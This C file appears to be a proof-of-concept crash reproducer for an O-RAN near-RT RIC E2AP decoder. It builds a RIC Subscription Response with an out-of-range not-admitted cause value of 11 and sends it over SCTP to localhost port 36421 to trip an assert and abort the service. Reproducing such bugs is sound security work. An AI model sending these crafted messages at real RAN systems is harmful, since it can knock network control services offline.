/* PB1-SIM-002: Crash at e2ap_msg_dec_asn.c:685
 * Sends a RIC Subscription Response with cause.ricRequest = 11
 * which exceeds the assert(< 11) in the subscription response decoder's
 * not-admitted cause switch. The stricter bound in e2ap_dec_subscription_response
 * fires SIGABRT.
 *
 * Compile with --needs-asn (links against libnear_ric.a + ASN.1 includes).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>

#include "E2AP-PDU.h"
#include "SuccessfulOutcome.h"
#include "RICsubscriptionResponse.h"
#include "ProtocolIE-SingleContainer.h"
#include "RICaction-Admitted-Item.h"
#include "RICaction-NotAdmitted-Item.h"
#include "Cause.h"

#define E2AP_PPID 18

static int encode_and_send(E2AP_PDU_t *pdu, const char *host, int port) {
    uint8_t buf[4096];
    asn_enc_rval_t er = asn_encode_to_buffer(NULL, ATS_ALIGNED_BASIC_PER,
                                              &asn_DEF_E2AP_PDU, pdu,
                                              buf, sizeof(buf));
    if (er.encoded < 0) {
        fprintf(stderr, "PER encode failed: %s\n", er.failed_type->name);
        return -1;
    }
    size_t n = (er.encoded + 7) / 8;
    printf("INJECT encoded %zu bytes\n", n);

    int fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (fd < 0) { perror("socket"); return -1; }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    inet_pton(AF_INET, host, &addr.sin_addr);

    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect"); close(fd); return -1;
    }
    printf("INJECT connected %s:%d\n", host, port);

    int ret = sctp_sendmsg(fd, buf, n, NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); close(fd); return -1; }
    printf("INJECT sent %d bytes\n", ret);

    usleep(2000000);
    close(fd);
    return 0;
}

int main(void) {
    E2AP_PDU_t *pdu = calloc(1, sizeof(*pdu));
    pdu->present = E2AP_PDU_PR_successfulOutcome;
    pdu->choice.successfulOutcome = calloc(1, sizeof(SuccessfulOutcome_t));

    SuccessfulOutcome_t *so = pdu->choice.successfulOutcome;
    so->procedureCode = 8; /* RICsubscription */
    so->criticality = Criticality_reject;
    so->value.present = SuccessfulOutcome__value_PR_RICsubscriptionResponse;

    RICsubscriptionResponse_t *resp = &so->value.choice.RICsubscriptionResponse;

    /* IE 1: RICrequestID */
    RICsubscriptionResponse_IEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = ProtocolIE_ID_id_RICrequestID;
    ie1->criticality = Criticality_reject;
    ie1->value.present = RICsubscriptionResponse_IEs__value_PR_RICrequestID;
    ie1->value.choice.RICrequestID.ricRequestorID = 1021;
    ie1->value.choice.RICrequestID.ricInstanceID = 0;
    asn_sequence_add(&resp->protocolIEs.list, ie1);

    /* IE 2: RANfunctionID */
    RICsubscriptionResponse_IEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = ProtocolIE_ID_id_RANfunctionID;
    ie2->criticality = Criticality_reject;
    ie2->value.present = RICsubscriptionResponse_IEs__value_PR_RANfunctionID;
    ie2->value.choice.RANfunctionID = 2;
    asn_sequence_add(&resp->protocolIEs.list, ie2);

    /* IE 3: RICaction-Admitted-List (1 admitted action) */
    RICsubscriptionResponse_IEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = ProtocolIE_ID_id_RICactions_Admitted;
    ie3->criticality = Criticality_reject;
    ie3->value.present = RICsubscriptionResponse_IEs__value_PR_RICaction_Admitted_List;

    RICaction_Admitted_ItemIEs_t *adm = calloc(1, sizeof(*adm));
    adm->id = ProtocolIE_ID_id_RICaction_Admitted_Item;
    adm->criticality = Criticality_ignore;
    adm->value.present = RICaction_Admitted_ItemIEs__value_PR_RICaction_Admitted_Item;
    adm->value.choice.RICaction_Admitted_Item.ricActionID = 0;
    asn_sequence_add(&ie3->value.choice.RICaction_Admitted_List.list, adm);

    asn_sequence_add(&resp->protocolIEs.list, ie3);

    /* IE 4: RICaction-NotAdmitted-List (1 not-admitted, cause.ricRequest = 11) */
    RICsubscriptionResponse_IEs_t *ie4 = calloc(1, sizeof(*ie4));
    ie4->id = ProtocolIE_ID_id_RICactions_NotAdmitted;
    ie4->criticality = Criticality_reject;
    ie4->value.present = RICsubscriptionResponse_IEs__value_PR_RICaction_NotAdmitted_List;

    RICaction_NotAdmitted_ItemIEs_t *nadm = calloc(1, sizeof(*nadm));
    nadm->id = ProtocolIE_ID_id_RICaction_NotAdmitted_Item;
    nadm->criticality = Criticality_ignore;
    nadm->value.present = RICaction_NotAdmitted_ItemIEs__value_PR_RICaction_NotAdmitted_Item;
    nadm->value.choice.RICaction_NotAdmitted_Item.ricActionID = 1;
    nadm->value.choice.RICaction_NotAdmitted_Item.cause.present = Cause_PR_ricRequest;
    nadm->value.choice.RICaction_NotAdmitted_Item.cause.choice.ricRequest = 11;
    /* 11 = CauseRICrequest_control_failed_to_execute, exceeds assert(< 11) */

    asn_sequence_add(&ie4->value.choice.RICaction_NotAdmitted_List.list, nadm);
    asn_sequence_add(&resp->protocolIEs.list, ie4);

    int rc = encode_and_send(pdu, "127.0.0.1", 36421);
    ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
    return rc < 0 ? 1 : 0;
}
